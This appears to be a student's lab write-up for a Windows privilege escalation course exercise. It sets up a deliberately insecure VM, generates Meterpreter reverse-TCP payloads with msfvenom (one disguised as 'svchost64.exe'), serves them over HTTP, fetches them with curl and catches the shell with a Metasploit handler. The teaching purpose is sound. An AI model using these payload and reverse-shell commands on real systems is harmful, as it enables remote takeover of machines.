# Task 1: SKIP TASK

# Task 2: *Setup Vulnerable VM* 

* *Objective*: Setup insecure settings on Windows 10 VM that allow local privilege escalation.

1. Download the winlocalpriv_escalation.zip file from Canvas. Password for the archive is: password. 

2. Unzip the file and open an elevated Powershell prompt, change to the directory of the unzipped file.
Run:
   * `.\Setup-Lab.ps1 -BenignServicePath “./benign-service/benign-service.exe” -ExploitPayloadPath "exploit-payload/exploit-payload.exe" -LabUser "champuser"`

*** 
<img width="455" height="260" alt="image" src="https://github.com/user-attachments/assets/c3db2ee3-383d-4076-bb7a-d41c727c6fc4" />

***
### Tech Journal Questions: 
1. Document the bypass method.
   * .
2. Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited.
   * .
3. Provide links to  resources that show how to exploit the vulnerabilities.
   * .
4. Write a short summary on how to exploit each vulnerability.
   * .
5. Write a short summary on how to fix each vulnerability.
   * .

# Task 3: *SKIP TASK*

# Task 4: Exploitation
## Objective: 

> Create a payload with msfvenom, start a Metasploit listener, and Elevate ‘champuser’ to the SYSTEM context

### Kali VM: 
* In a terminal execute the two commands below, where LHOST = Kali IP and LPORT = The port you want to listen on: 
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.49 LPORT=4444 -f exe > svchost64.exe`
   * `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.17.49 LPORT=4444 -f msi > elevate.msi`

* Set up another connection on a kali port with the following command: 
   * `python3 -m http.server 8000`

### Windows VM: 
* On your windows vm curl the executable you just created on Kali
   * `curl.exe http://10.0.17.49:8000/svchost64.exe -o svchost64.exe`
   * `curl.exe http://10.0.17.49:8000/elevate.msi -o elevate.msi`

### Kali VM: 
* Open the msfconsole with the following command: 
   * `msfconsole -q`
* Input this into the console
   * jobs -K 
   * use exploit/multi/handler
   * set payload windows/x64/meterpreter/reverse_tcp
   * set LHOST <IP>
   * set LPORT <PORT>
   * set ExitOnSession false
   * exploit -j

* To confirm that it is running on the background of windows: 
   * jobs






